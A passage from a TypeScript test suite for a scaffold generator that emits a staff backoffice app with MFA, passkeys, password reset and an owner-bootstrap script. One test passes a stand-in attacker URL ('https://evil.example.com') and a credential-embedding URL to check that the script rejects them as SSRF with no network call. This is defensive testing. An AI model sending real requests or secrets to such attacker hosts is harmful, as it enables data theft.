  assert.doesNotMatch(proYaml, /request_changes_workflow/)

  const privateFreeYaml = buildCodeRabbitYamlContent({
    reviewer: { provider: 'coderabbit', plan: 'free', reviewDrafts: false },
    mainBranch: 'main',
    devBranch: 'dev',
    isPublic: false,
  })
  assert.match(privateFreeYaml, /auto_approvals:\n\s+enabled:\s*false/)
  assert.doesNotMatch(privateFreeYaml, /min_blocking_severity/)

  const repoCrYaml = readFileSync(join(process.cwd(), '.coderabbit.yaml'), 'utf8')
  assert.match(repoCrYaml, /profile:\s*"(?:quiet|chill)"/)
  assert.doesNotMatch(repoCrYaml, /eggysh\/platform/)
})

test('backoffice-scaffold documents explicit BACKOFFICE_TAILSCALE_ALLOW_CGNAT_ASN=1 opt-in and supports --allow-cgnat-asn', async () => {
  const boScaffoldMod = await import('../src/blueprints/backoffice-scaffold.ts')
  const provSrc = boScaffoldMod.buildBackofficeProvisionScriptMjs({
    brandName: 'Acme',
    repoName: 'acme-app',
    backofficeOrigin: 'https://backoffice.acme.example',
  })
  const blueprintMd = boScaffoldMod.buildBackofficeBlueprintMarkdown({
    brandName: 'Acme',
    repoName: 'acme-app',
    presetCode: 'b44FiwNyC',
    defaultTheme: 'dark',
    backofficeOrigin: 'https://backoffice.acme.example',
  })
  assert.match(provSrc, /--allow-cgnat-asn/)
  assert.match(provSrc, /--disallow-cgnat-asn/)
  assert.match(provSrc, /BACKOFFICE_TAILSCALE_STRICT_EXACT_IP/)
  assert.match(provSrc, /vercelEnvToSync/)
  assert.match(blueprintMd, /BACKOFFICE_TAILSCALE_ALLOW_CGNAT_ASN=1/)
  assert.match(blueprintMd, /--allow-cgnat-asn/)

  const scaffoldFiles = boScaffoldMod.buildRunnableBackofficeAppFiles({
    brandName: 'Acme',
    repoName: 'acme-app',
    description: 'Acme Backoffice',
    defaultTheme: 'dark',
    backofficeOrigin: 'https://backoffice.acme.example',
    prodOrigin: 'https://acme.example',
    shadcn: createDefaultShadcnConfiguration(),
  })
  const sessionServer = scaffoldFiles.find(([p]) => p === 'apps/backoffice/lib/backoffice-session-server.ts')?.[1] || ''
  const authRoute = scaffoldFiles.find(([p]) => p === 'apps/backoffice/app/api/auth/[action]/route.ts')?.[1] || ''
  const googleCallback = scaffoldFiles.find(([p]) => p === 'apps/backoffice/app/api/auth/callback/google/route.ts')?.[1] || ''
  const securityTab = scaffoldFiles.find(([p]) => p === 'apps/backoffice/components/views/security-tab.tsx')?.[1] || ''
  assert.match(sessionServer, /export function deriveStaffTotpBase32Secret/)
  assert.match(sessionServer, /verifyTotpCode\(\{\s*secret:\s*deriveStaffTotpBase32Secret\(liveAccount\.totpSecretHex\)/)
  assert.doesNotMatch(sessionServer, /verifyTotpCode\(liveAccount\.totpSecretHex,/)
  assert.match(sessionServer, /TWILIO_FROM_NUMBER/)
  assert.doesNotMatch(sessionServer, /TELEGRAM_STAFF_CHAT_ID/)
  assert.match(sessionServer, /STAFF_OTP_SEND_LUA/)
  assert.match(sessionServer, /STAFF_MFA_CONSUME_CHALLENGE_LUA/)
  assert.match(sessionServer, /OK_IDEMPOTENT/)
  assert.match(sessionServer, /bo:staff:mfa_rc_chal:/)
  assert.match(sessionServer, /parsePendingMfaChallengePayload\(rawCookie/)
  assert.match(sessionServer, /patchMode == 'replace_totp'/)
  assert.match(sessionServer, /elseif op == 'append_passkey' then/)
  assert.match(sessionServer, /elseif op == 'update_passkey_sign_count' then/)
  assert.match(sessionServer, /elseif op == 'enroll_phone_channel' then/)
  assert.match(sessionServer, /elseif op == 'remove_phone_channel' then/)
  assert.match(sessionServer, /elseif op == 'reset_password' then/)
  assert.match(sessionServer, /patchMode == 'replace_password'/)
  assert.match(sessionServer, /patchMode == 'replace_role'/)
  assert.match(sessionServer, /WHATSAPP_PHONE_NUMBER_ID/)
  assert.match(sessionServer, /export async function sendBackofficePhoneEnrollmentOtp/)
  assert.match(sessionServer, /export async function confirmBackofficePhoneEnrollment/)
  assert.match(sessionServer, /export async function removeBackofficePhoneChannel/)
  assert.match(sessionServer, /export async function verifyBackofficePasswordResetToken/)
  assert.match(sessionServer, /op == 'reserve'/)
  assert.match(sessionServer, /op === 'release'/)
  assert.match(authRoute, /action === 'enable-totp'/)
  assert.match(authRoute, /action === 'enroll-phone-send'/)
  assert.match(authRoute, /action === 'enroll-phone-verify'/)
  assert.match(authRoute, /action === 'unenroll-phone-channel'/)
  assert.match(authRoute, /createBackofficePasswordResetToken/)
  assert.match(authRoute, /resetStaffPasswordWithToken\(body\.token, password\)/)
  assert.match(sessionServer, /export async function markBackofficePasswordResetTokenUsed/)
  assert.match(authRoute, /excludeCredentials:\s*listPasskeyAllowCredentials\(viewer\.user\.id\)/)
  assert.match(authRoute, /ERR_MFA_RATE_LIMITED/)
  assert.match(authRoute, /disableStaffTotp\(code, targetStaff,/)
  assert.match(authRoute, /setBackofficeSessionCookie\(res, nextSid\)/)
  assert.match(authRoute, /BACKOFFICE_OAUTH_PKCE_COOKIE/)
  assert.match(googleCallback, /decryptJsonEnvelope/)
  assert.match(googleCallback, /https:\/\/oauth2\.googleapis\.com\/token/)
  assert.match(googleCallback, /https:\/\/openidconnect\.googleapis\.com\/v1\/userinfo/)
  assert.match(googleCallback, /getStaffAccountByEmail/)
  assert.match(googleCallback, /staff\.totpEnabled/)
  assert.match(securityTab, /\/api\/auth\/enable-totp/)
  assert.match(sessionServer, /verifyStaffPasskeyAssertion/)
  assert.match(sessionServer, /verifyCryptoSignature/)
  assert.match(authRoute, /action === 'passkey-options'/)
  assert.match(authRoute, /A verified WebAuthn Passkey assertion is required\./)
  assert.doesNotMatch(authRoute, /const devStaff = getStaffAccountRecord\(\)/)
  assert.doesNotMatch(googleCallback, /const devStaff = getStaffAccountRecord\(\)/)

  const uiBlocksTsx = boScaffoldMod.buildBackofficeScaffoldingBlocksTsx({
    brandName: 'Acme',
  })
  assert.doesNotMatch(uiBlocksTsx, /setMfaRequired/)

  const ownerBootSrc = boScaffoldMod.buildBackofficeOwnerBootstrapScriptMjs({
    brandName: 'Acme',
    backofficeOrigin: 'https://backoffice.acme.example',
  })
  assert.match(ownerBootSrc, /preserveOwnerIdentity\s*=/)
  assert.match(ownerBootSrc, /if \(!preserveOwnerIdentity && retiredOwnerIds\.length > 0\)/)
  assert.match(sessionServer, /ERR_CANNOT_REMOVE_LAST_ADMIN/)
  assert.match(sessionServer, /ERR_AUTH_STALE/)
  assert.match(sessionServer, /ERR_MFA_AUTH_STALE/)
  assert.match(sessionServer, /consume_totp_challenge/)
  assert.match(sessionServer, /\/<\(\[\^>\\s\]\+@\[\^>\\s\]\+\)>\//)
  assert.match(sessionServer, /\/google\\\.com\$\|googlemail\\\.com\$\/i/)
  assert.match(sessionServer, /ERR_PASSKEY_AUTH_STALE/)
  assert.match(sessionServer, /ERR_PASSKEY_REQUIRES_PERMANENT_PASSWORD/)
  assert.match(sessionServer, /withExclusiveFileLockSync/)
  assert.match(sessionServer, /writeFileAtomicSync/)
  assert.match(authRoute, /listPasskeyAllowCredentials\(viewer\.user\.id\)/)
  assert.match(securityTab, /\/api\/auth\/enroll-phone-send/)
  assert.match(securityTab, /\/api\/auth\/enroll-phone-verify/)
  assert.match(securityTab, /\/api\/auth\/unenroll-phone-channel/)
  assert.match(securityTab, /Reply STOP to opt out or HELP for help/)

  // Deterministic blueprint compiler guard: parse every emitted .ts/.tsx file with zero TypeScript/TSX syntax errors
  const babel = (await import('@babel/core')) as {
    parseSync: (
      code: string,
      opts: {
        filename: string
        sourceType: 'module'
        babelrc: boolean
        configFile: boolean
        parserOpts: { plugins: string[] }
      }
    ) => unknown
  }
  const filesToParse: Array<[string, string]> = [
    ...scaffoldFiles,
    ['eggy/scaffolding/backoffice-ui-blocks.tsx', uiBlocksTsx],
  ]
  for (const [relPath, content] of filesToParse) {
    if (!relPath.endsWith('.ts') && !relPath.endsWith('.tsx')) continue
    const ast = babel.parseSync(content, {
      filename: relPath,
      sourceType: 'module',
      babelrc: false,
      configFile: false,
      parserOpts: {
        plugins: relPath.endsWith('.tsx') ? ['typescript', 'jsx'] : ['typescript'],
      },
    })
    assert.ok(
      ast !== null && typeof ast === 'object',
      `Generated Backoffice blueprint ${relPath} failed TypeScript/TSX syntax parsing`
    )
  }

  // UI-to-API contract guard: every client fetch('/api/auth/<action>') must have a matching server handler
  const fetchedAuthActions = new Set<string>()
  for (const [relPath, content] of scaffoldFiles) {
    if (!relPath.endsWith('.tsx') && !relPath.endsWith('.ts')) continue
    for (const match of content.matchAll(/fetch\(['"`]\/api\/auth\/([a-z0-9-]+)['"`]/g)) {
      if (match[1]) fetchedAuthActions.add(match[1])
    }
  }
  assert.ok(fetchedAuthActions.size >= 8, 'Expected generated Backoffice UI to wire /api/auth/* routes')
  for (const action of fetchedAuthActions) {
    assert.ok(
      authRoute.includes(`action === '${action}'`),
      `Generated Backoffice UI calls /api/auth/${action} without a matching handler in route.ts`
    )
  }

  // Review 6504146954 concurrency, single-session receipt, password-reset CAS, and CGNAT guards
  const provisionBackoffice =
    scaffoldFiles.find(([rel]) => rel === 'scripts/provision-backoffice.mjs')?.[1] ?? ''

  // 1. Live Redis array Lua ops (passkeys & phone channels) + gated revokedSidsKey loop
  assert.ok(!sessionServer.includes("patchMode == 'replace_passkeys'"))
  assert.ok(!sessionServer.includes("patchMode == 'replace_phone'"))
  assert.ok(
    sessionServer.includes(
      "elseif op == 'upsert_account' and ARGV[5] == 'replace_password' then"
    )
  )

  // 2. Single-session recovery-code receipt + pre-reserve crash recovery
  assert.ok(sessionServer.includes('STAFF_CHECK_RECOVERY_RECEIPT_LUA'))
  assert.ok(sessionServer.includes("return 'OK_IDEMPOTENT:' .. recSid"))
  assert.ok(sessionServer.includes('isRecordedStaffSessionStillValid'))
  const preReserveIdx = sessionServer.indexOf('const existingReceipt = await lookupRecordedRecoveryReceipt(')
  const reserveIdx = sessionServer.indexOf(
    "const reservation = await runMfaAttemptOp('reserve', liveAccount.id, pending.challengeId)"
  )
  assert.ok(preReserveIdx > 0 && reserveIdx > preReserveIdx, 'Recovery receipt must be checked before reserve')
  assert.ok(authRoute.includes('verification.sessionId ?? createStaffSessionId(verification.staffId)'))

  // 3. excludeCredentials declared on SecurityTab optData type
  assert.ok(securityTab.includes("excludeCredentials?: Array<{ id: string; type?: 'public-key' }>"))

  // 4. Atomic password-reset CAS + single-use token marker
  assert.ok(sessionServer.includes('export async function resetStaffPasswordWithToken('))
  assert.ok(sessionServer.includes('ERR_RESET_TOKEN_USED'))
  assert.ok(sessionServer.includes('ERR_RESET_TOKEN_STALE'))

  // 5. Separate password-reset send throttle keys (isolated from phone MFA budget)
  assert.ok(sessionServer.includes('bo:staff:pwreset_cd:'))
  assert.ok(sessionServer.includes('bo:staff:pwreset_budget:'))
  assert.ok(!sessionServer.includes("return reservePhoneOtpSendSlot(staffId, 'sms')"))

  // 6. Login phone OTP bound to active phoneE164 + delivering channel & atomically verified in Redis
  assert.ok(
    sessionServer.includes(
      'computePhoneOtpChallengeTag(account.id, `${otpChannel}:${activePhone}:${otpCode}`)'
    )
  )
  assert.ok(
    sessionServer.includes(
      'computePhoneOtpChallengeTag(liveAccount.id, `${pending.otpChannel}:${activePhone}:${cleanCode}`)'
    )
  )
  assert.ok(sessionServer.includes("elseif op == 'consume_phone_otp_challenge' then"))

  // 7. CGNAT explicit process env '0'/'1' pass-through + local file '0' withdrawal + legacy alias compatibility + strictExactIp '1' forwarding (never template default '0')
  assert.ok(provisionBackoffice.includes("explicitProcessCgnat === '0' || explicitProcessCgnat === '1'"))
  assert.ok(provisionBackoffice.includes("allowCgnatAsn === '0'"))
  assert.ok(provisionBackoffice.includes("strictExactIp === '0' || strictExactIp === '1'"))
  assert.ok(
    provisionBackoffice.includes(
      "pick('BACKOFFICE_TAILSCALE_ALLOW_CGNAT_ASN', 'EGGY_BACKOFFICE_TAILSCALE_ALLOW_CGNAT_ASN')"
    )
  )

  // 8. Atomic owner reset, passkey session CAS, permanent-password fallback, single-file atomic persistence, & persisted local receipts
  assert.ok(ownerBootSrc.includes('const replacedOwnerId ='))
  assert.ok(ownerBootSrc.includes('OWNER_BOOTSTRAP_UPSTASH_LUA'))
  assert.doesNotMatch(ownerBootSrc, /writeAtomic0600\([^)]*\.webauthn\.json/)
  assert.ok(!ownerBootSrc.includes('.commit.json'))
  assert.ok(sessionServer.includes("'bo:staff:webauthn_passkeys'"))
  assert.ok(!sessionServer.includes('WEBAUTHN_STORE_PATH'))
  assert.ok(sessionServer.includes('withExclusiveFileLockSync'))
  assert.ok(sessionServer.includes('writeFileAtomicSync'))
  assert.ok(sessionServer.includes('consumedRecoveryReceipts: Object.fromEntries('))
  assert.ok(sessionServer.includes('consumedMfaChallenges: Object.fromEntries('))
  assert.ok(sessionServer.includes('ERR_PASSKEY_AUTH_STALE'))
  assert.ok(sessionServer.includes('ERR_PASSKEY_REQUIRES_PERMANENT_PASSWORD'))
  assert.ok(!sessionServer.includes('bo:staff:mfa_rc_unack:'))
  assert.ok(!sessionServer.includes('acknowledgeStaffRecoveryReceipt'))
  assert.ok(sessionServer.includes('ERR_ENROLL_AUTH_STALE'))
  assert.ok(sessionServer.includes('MFA_RECOVERY_RECEIPT_TTL_SEC'))
  assert.ok(sessionServer.includes('local function releaseMfaAttemptKeys('))
  assert.ok(sessionServer.includes('local consumedKey = KEYS[6]'))
  assert.ok(sessionServer.includes('(revokedStaffBeforeMs.get(account.id) ?? 0) + 1'))
  assert.ok(authRoute.includes('checkPendingMfaChallengeAvailable(pendingStaff.id, pending.challengeId)'))
  assert.ok(authRoute.includes('invalidatePendingMfaChallenge(pendingMfa.challengeId)'))
  assert.ok(
    authRoute.includes('const allowCredentials = pendingMfa ? listPasskeyAllowCredentials(pendingMfa.staffId) : []')
  )
  assert.ok(securityTab.includes("residentKey: 'required'"))
  assert.ok(securityTab.includes('requireResidentKey: true'))
  assert.ok(sessionServer.includes('existingIssuedAtMs?: number'))
  assert.ok(sessionServer.includes("return 'MISMATCH'"))
  assert.ok(authRoute.includes('pending.issuedAtMs'))

  const secretPolicy = await import('../src/blueprints/secret-env-policy.ts')
  assert.equal(secretPolicy.PUBLIC_PLAIN_ENV_KEYS.has('BACKOFFICE_TAILSCALE_STRICT_EXACT_IP'), true)
  assert.equal(secretPolicy.PUBLIC_PLAIN_ENV_KEYS.has('EGGY_BACKOFFICE_TAILSCALE_STRICT_EXACT_IP'), true)
})

test('createGitopsGitHubClient findCommentWithMarker supports authorLogin, excludeAuthorLogins, and bodyMustInclude', async () => {
  const { createServer } = await import('node:http')
  const server = createServer((req, res) => {
    if (req.url?.includes('/issues/42/comments')) {
      res.writeHead(200, { 'Content-Type': 'application/json' })
      res.end(
        JSON.stringify([
          {
            id: 101,
            user: { type: 'Bot', login: 'other-bot[bot]' },
            body: '<!-- eggy-app:review:abc123 -->\n@coderabbitai review',
          },
          {
            id: 102,
            user: { type: 'Bot', login: 'eggysh[bot]' },
            body: '<!-- eggy-app:review:abc123 -->\nstatus note without command',
          },
          {
            id: 103,
            user: { type: 'Bot', login: 'eggysh[bot]' },
            body: '<!-- eggy-app:review:abc123 -->\n@coderabbitai review',
          },
        ])
      )
      return
    }
    res.writeHead(404)
    res.end('{}')
  })
  await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', resolve))
  const addr = server.address() as { port: number }
  try {
    const gh = createGitopsGitHubClient({
      token: 'ghs_fixture_token',
      repository: 'eggysh/demo',
      apiUrl: `http://127.0.0.1:${addr.port}`,
    })
    const strictHit = await gh.findCommentWithMarker(42, '<!-- eggy-app:review:abc123 -->', {
      authorLogin: 'eggysh[bot]',
      bodyMustInclude: '@coderabbitai review',
    })
    assert.equal(strictHit?.id, 103)

    const excludedHit = await gh.findCommentWithMarker(42, '<!-- eggy-app:review:abc123 -->', {
      excludeAuthorLogins: ['other-bot[bot]'],
      bodyMustInclude: '@coderabbitai review',
    })
    assert.equal(excludedHit?.id, 103)

    const tokenHit = await gh.findCommentWithMarker(42, '<!-- eggy-app:review:abc123 -->', {
      authorLoginMustInclude: 'eggy[bot]',
      bodyMustInclude: '@coderabbitai review',
    })
    assert.equal(tokenHit?.id, 103)

    const missAuthor = await gh.findCommentWithMarker(42, '<!-- eggy-app:review:abc123 -->', {
      authorLogin: 'different-app[bot]',
      bodyMustInclude: '@coderabbitai review',
    })
    assert.equal(missAuthor, null)
  } finally {
    await new Promise<void>((resolve) => server.close(() => resolve()))
  }
})

test('bootstrap-backoffice-owner.mjs enforces anti-SSRF Upstash validation, executes atomic Upstash EVAL bootstrap, retires auth factors on --production --reset, and omits local store creds on --no-bootstrap-owner', async () => {
  const { execFile } = await import('node:child_process')
  const { createHash, generateKeyPairSync, sign: cryptoSign } = await import('node:crypto')
  const { createServer } = await import('node:http')
  const { pathToFileURL } = await import('node:url')
  const { promisify } = await import('node:util')
  const execFileAsync = promisify(execFile)
  const boScaffoldMod = await import('../src/blueprints/backoffice-scaffold.ts')
  const bootDir = mkdtempSync(join(tmpdir(), 'eggy-bo-local-align-'))
  const scriptsDir = join(bootDir, 'scripts')
  mkdirSync(scriptsDir, { recursive: true })
  const scriptPath = join(scriptsDir, 'bootstrap-backoffice-owner.mjs')
  const provScriptPath = join(scriptsDir, 'provision-backoffice.mjs')
  const storePath = join(bootDir, '.eggy-backoffice-staff.json')
  const ownerEnvPath = join(bootDir, '.env.backoffice-owner.local')
  writeFileSync(
    scriptPath,
    boScaffoldMod.buildBackofficeOwnerBootstrapScriptMjs({
      brandName: 'Acme',
      backofficeOrigin: 'https://backoffice.acme.example',
    }),
    'utf8'
  )
  writeFileSync(
    provScriptPath,
    boScaffoldMod.buildBackofficeProvisionScriptMjs({
      brandName: 'Acme',
      repoName: 'acme-app',
      backofficeOrigin: 'https://backoffice.acme.example',
    }),
    'utf8'
  )

  const evalRequests: unknown[][] = []
  const server = createServer((req, res) => {
    const chunks: Buffer[] = []
    req.on('data', (c) => chunks.push(Buffer.from(c)))
    req.on('end', () => {
      const parsed = JSON.parse(Buffer.concat(chunks).toString('utf8')) as unknown[]
      evalRequests.push(parsed)
      res.writeHead(200, { 'Content-Type': 'application/json' })
      res.end(
        JSON.stringify({
          result: JSON.stringify({
            id: 'bo_owner_01',
            totpSecretHex: String(parsed[9] || '0123456789abcdef0123456789abcdef01234567'),
            preserved: false,
          }),
        })
      )
    })
  })
  await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', resolve))
  const addr = server.address() as { port: number }
  const upstashUrl = `http://127.0.0.1:${addr.port}`

  try {
    // 1a. Non-HTTPS / non-*.upstash.io URL (or embedded credentials) MUST fail closed against SSRF with zero requests
    for (const badUrl of [upstashUrl, 'https://user:pass@demo.upstash.io', 'https://evil.example.com']) {
      await assert.rejects(
        () =>
          execFileAsync(process.execPath, [scriptPath, '--email', 'owner@acme.example'], {
            cwd: bootDir,
            encoding: 'utf8',
            env: {
              ...process.env,
              EGGY_ALLOW_LOOPBACK_UPSTASH_FOR_TESTS: '',
              UPSTASH_REDIS_REST_URL: badUrl,
              UPSTASH_REDIS_REST_TOKEN: 'tok_test',
              RESEND_API_KEY: '',
            },
          }),
        /UPSTASH_REDIS_REST_URL must/
      )
    }
    assert.equal(evalRequests.length, 0, 'SSRF-rejected Upstash URLs must never contact network')
    await assert.rejects(
      () =>
        execFileAsync(process.execPath, [scriptPath, '--email', 'owner@acme.example'], {
          cwd: bootDir,
          encoding: 'utf8',
          env: {
            ...process.env,
            EGGY_ALLOW_LOOPBACK_UPSTASH_FOR_TESTS: '1',
            UPSTASH_REDIS_REST_URL: upstashUrl,
            UPSTASH_REDIS_REST_TOKEN: 'tok_test',
            RESEND_API_KEY: '',
          },
        }),
      /pass --production to bootstrap Upstash Redis/
    )
    assert.equal(evalRequests.length, 0, 'Non-production run with Upstash configured must refuse before network call')
    assert.equal(existsSync(storePath), false)
    assert.equal(existsSync(ownerEnvPath), false)

    // 1b. Atomic Upstash EVAL Lua owner bootstrap executes 1 single EVAL without touching local staff file
    await execFileAsync(process.execPath, [scriptPath, '--production', '--email', 'owner@acme.example'], {
      cwd: bootDir,
      encoding: 'utf8',
      env: {
        ...process.env,
        EGGY_ALLOW_LOOPBACK_UPSTASH_FOR_TESTS: '1',
        UPSTASH_REDIS_REST_URL: upstashUrl,
        UPSTASH_REDIS_REST_TOKEN: 'tok_test',
        RESEND_API_KEY: '',
      },
    })
    assert.equal(evalRequests.length, 1)
    assert.equal(evalRequests[0]?.[0], 'EVAL')
    assert.equal(existsSync(storePath), false, 'Upstash bootstrap must not create local file store')
    assert.equal(existsSync(ownerEnvPath), true, 'Upstash bootstrap must write 0600 owner env file')
    rmSync(ownerEnvPath, { force: true })

    // 2. File-backed --production setup (without Upstash) succeeds and --production --reset retires prior owner password & P-256 passkey in the runtime
    await execFileAsync(process.execPath, [scriptPath, '--production', '--email', 'owner@acme.example'], {
      cwd: bootDir,
      encoding: 'utf8',
      env: {
        ...process.env,
        UPSTASH_REDIS_REST_URL: '',
        UPSTASH_REDIS_REST_TOKEN: '',
        RESEND_API_KEY: '',
      },
    })
    assert.equal(existsSync(storePath), true)
    assert.equal(existsSync(ownerEnvPath), true)
    const initialOwnerEnv = readFileSync(ownerEnvPath, 'utf8')
    const tempPassword1 = /^BACKOFFICE_OWNER_TEMP_PASSWORD=(.+)$/m.exec(initialOwnerEnv)?.[1]?.trim() || ''
    assert.ok(tempPassword1.length >= 24)
    const initialSnap = JSON.parse(readFileSync(storePath, 'utf8')) as {
      staff: Array<{ id: string; totpSecretHex: string }>
      webauthnPasskeys?: Record<string, unknown>
    }
    const initialOwnerId = initialSnap.staff[0]!.id
    const initialTotp = initialSnap.staff[0]!.totpSecretHex
    assert.equal(initialOwnerId, 'bo_owner_01')

    const { publicKey, privateKey } = generateKeyPairSync('ec', { namedCurve: 'prime256v1' })
    const spkiB64Url = publicKey.export({ format: 'der', type: 'spki' }).toString('base64url')
    writeFileSync(
      storePath,
      `${JSON.stringify(
        {
          ...initialSnap,
          webauthnPasskeys: {
            bo_owner_01: [
              {
                id: 'cred_prod_old',
                credentialId: 'cred_prod_old',
                label: 'Prod MacBook',
                publicKeySpkiBase64: spkiB64Url,
                coseAlgorithm: -7,
                signCount: 1,
                createdAt: '2026-01-01T00:00:00.000Z',
              },
            ],
          },
        },
        null,
        2
      )}\n`,
      'utf8'
    )

    const buildSignedPasskeyAssertion = (signCount: number, challenge: string) => {
      const chalB64 = Buffer.from(challenge, 'utf8').toString('base64url')
      const clientDataBuf = Buffer.from(
        JSON.stringify({
          type: 'webauthn.get',
          challenge: chalB64,
          origin: 'https://backoffice.acme.example',
        }),
        'utf8'
      )
      const rpHash = createHash('sha256').update('backoffice.acme.example').digest()
      const cntBuf = Buffer.alloc(4)
      cntBuf.writeUInt32BE(signCount, 0)
      const authDataBuf = Buffer.concat([rpHash, Buffer.from([0x05]), cntBuf])
      const signedPayload = Buffer.concat([authDataBuf, createHash('sha256').update(clientDataBuf).digest()])
      const sigBuf = cryptoSign('sha256', signedPayload, privateKey)
      return {
        credentialId: 'cred_prod_old',
        authenticatorData: authDataBuf.toString('base64url'),
        clientDataJSON: clientDataBuf.toString('base64url'),
        signature: sigBuf.toString('base64url'),
        userHandle: Buffer.from('bo_owner_01', 'utf8').toString('base64url'),
        expectedChallenge: chalB64,
        expectedOrigin: 'https://backoffice.acme.example',
        expectedRpId: 'backoffice.acme.example',
      }
    }

    const scaffoldFiles = boScaffoldMod.buildRunnableBackofficeAppFiles({
      brandName: 'Acme',
      repoName: 'acme-app',
      description: 'Acme Backoffice',
      defaultTheme: 'dark',
      backofficeOrigin: 'https://backoffice.acme.example',
      prodOrigin: 'https://acme.example',
      shadcn: createDefaultShadcnConfiguration(),
    })
    const sessionServerSrc =
      scaffoldFiles.find(([p]) => p === 'apps/backoffice/lib/backoffice-session-server.ts')?.[1] || ''
    const bodyStartIdx = sessionServerSrc.indexOf('export const BACKOFFICE_SESSION_COOKIE')
    assert.ok(bodyStartIdx > 0)
    const authHarnessTs = join(bootDir, 'prod-reset-auth-harness.ts')
    writeFileSync(
      authHarnessTs,
      `import { createHash, createHmac, createPublicKey, randomBytes, randomUUID, scryptSync, timingSafeEqual, verify as verifyCryptoSignature } from 'node:crypto'\n` +
        `import { resolveMx as dnsResolveMx } from 'node:dns/promises'\n` +
        `import { closeSync, existsSync, lstatSync, openSync, readFileSync, realpathSync, renameSync, statSync, unlinkSync, writeFileSync } from 'node:fs'\n` +
        `import { basename, dirname, isAbsolute, join, relative, resolve } from 'node:path'\n` +
        `const cache = <T extends (...args: any[]) => any>(fn: T): T => fn\n` +
        `const cookies = async () => ({ get: () => undefined, set: () => {}, delete: () => {} })\n` +
        `const NextResponse = { json: (body: unknown, init?: { status?: number }) => ({ body, status: init?.status ?? 200 }) }\n` +
        `const generateNumericOtpCode = () => '123456'\n` +
        `const generateRecoveryCodes = () => ['AAAA-BBBB', 'CCCC-DDDD']\n` +
        `const generateTotpSecretHex = () => '0123456789abcdef0123456789abcdef01234567'\n` +
        `const hashPasswordScrypt = (pw: string) => {\n` +
        `  const salt = randomBytes(16)\n` +
        `  const d = scryptSync(pw, salt, 64, { N: 16384, r: 8, p: 1, maxmem: 32 * 1024 * 1024 }).toString('hex')\n` +
        `  return \`scrypt$16384$8$1$\${salt.toString('hex')}$\${d}\`\n` +
        `}\n` +
        `const verifyPasswordScrypt = (pw: string, hash: string) => {\n` +
        `  const parts = String(hash || '').split('$')\n` +
        `  if (parts.length !== 6 || parts[0] !== 'scrypt') return false\n` +
        `  const expected = Buffer.from(parts[5]!, 'hex')\n` +
        `  const actual = scryptSync(pw, Buffer.from(parts[4]!, 'hex'), expected.length, { N: Number(parts[1]), r: Number(parts[2]), p: Number(parts[3]), maxmem: 32 * 1024 * 1024 })\n` +
        `  return actual.length === expected.length && timingSafeEqual(actual, expected)\n` +
        `}\n` +
        `const hashRecoveryCode = (c: string) => createHash('sha256').update(c).digest('hex')\n` +
        `const isSameOriginRequest = () => true\n` +
        `const signHmacSessionToken = () => 'tok'\n` +
        `const verifyHmacSessionToken = () => null\n` +
        `const verifyTotpCode = () => ({ valid: true, matchedStep: 1 })\n` +
        `const createInitialBackofficeSnapshot = () => ({ staff: [], users: [], cookies: [], cookieSessions: [], cookieReceipts: [], emails: [], alerts: [], watchdogServices: [], tickets: [], incidents: [], audits: [], notifications: [] } as any)\n` +
        `type BackofficeActiveSessionCookieRow = any\n` +
        `type BackofficeAuditRow = any\n` +
        `type BackofficeCookieConsentRow = any\n` +
        `type BackofficeCookieReceiptRow = any\n` +
        `type BackofficeEmailRow = any\n` +
        `type BackofficeSnapshot = any\n` +
        `type BackofficeStaffRow = any\n` +
        `type BackofficeThirdPartyAlertRow = any\n` +
        `type BackofficeThirdPartyWatchdogRow = any\n` +
        `type BackofficeUserRow = any\n` +
        `type BackofficeViewer = any\n` +
        `type PhoneOtpChannel = 'whatsapp' | 'telegram' | 'sms'\n` +
        `type StaffRole = 'superadmin' | 'admin' | 'support' | 'readonly'\n` +
        `const resolveBackofficeOrigin = () => 'https://backoffice.acme.example'\n` +
        `const SITE_NAME = 'Acme Backoffice'\n` +
        `void dnsResolveMx; void createHmac; void createPublicKey; void timingSafeEqual; void verifyCryptoSignature; void cookies; void NextResponse; void generateNumericOtpCode; void generateRecoveryCodes; void generateTotpSecretHex; void hashPasswordScrypt; void hashRecoveryCode; void isSameOriginRequest; void signHmacSessionToken; void verifyHmacSessionToken; void verifyTotpCode; void createInitialBackofficeSnapshot; void resolveBackofficeOrigin\n` +
        sessionServerSrc.slice(bodyStartIdx),
      'utf8'
    )

    const prevStoreEnv = process.env.BACKOFFICE_STAFF_STORE_PATH
    const prevUpstashUrl = process.env.UPSTASH_REDIS_REST_URL
    const prevUpstashTok = process.env.UPSTASH_REDIS_REST_TOKEN
    const prevOwnerEmail = process.env.BACKOFFICE_OWNER_EMAIL
    const prevOwnerHash = process.env.BACKOFFICE_OWNER_PASSWORD_HASH
    process.env.BACKOFFICE_STAFF_STORE_PATH = storePath
    delete process.env.UPSTASH_REDIS_REST_URL
    delete process.env.UPSTASH_REDIS_REST_TOKEN
    process.env.BACKOFFICE_OWNER_EMAIL = 'owner@acme.example'
    delete process.env.BACKOFFICE_OWNER_PASSWORD_HASH
    try {
      const preResetMod = (await import(pathToFileURL(authHarnessTs).href)) as {
        ensureStaffStateHydrated: () => Promise<void>
        getStaffAccountByEmail: (email: string) => { id: string; passwordHash: string } | null
        verifyStaffPassword: (password: string, account: { id: string; passwordHash: string }) => boolean
        listPasskeyAllowCredentials: (identifier?: string) => Array<{ id: string; type: 'public-key' }>
        verifyStaffPasskeyAssertion: (params: Record<string, string>) => Promise<{ id: string } | null>
      }
      await preResetMod.ensureStaffStateHydrated()
      const preOwner = preResetMod.getStaffAccountByEmail('owner@acme.example')
      assert.equal(preOwner?.id, 'bo_owner_01')
      assert.equal(preResetMod.verifyStaffPassword(tempPassword1, preOwner!), true)
      const prePasskeyAuth = await preResetMod.verifyStaffPasskeyAssertion(
        buildSignedPasskeyAssertion(2, 'chal_pre_reset_1')
      )
      assert.equal(prePasskeyAuth?.id, 'bo_owner_01', 'passkey must authenticate before --production --reset')

      // Execute file-backed --production --reset and verify actual runtime authentication outcome
      await execFileAsync(process.execPath, [scriptPath, '--production', '--email', 'owner@acme.example', '--reset'], {
        cwd: bootDir,
        encoding: 'utf8',
        env: {
          ...process.env,
          UPSTASH_REDIS_REST_URL: '',
          UPSTASH_REDIS_REST_TOKEN: '',
          RESEND_API_KEY: '',
        },
      })
      const postResetOwnerEnv = readFileSync(ownerEnvPath, 'utf8')
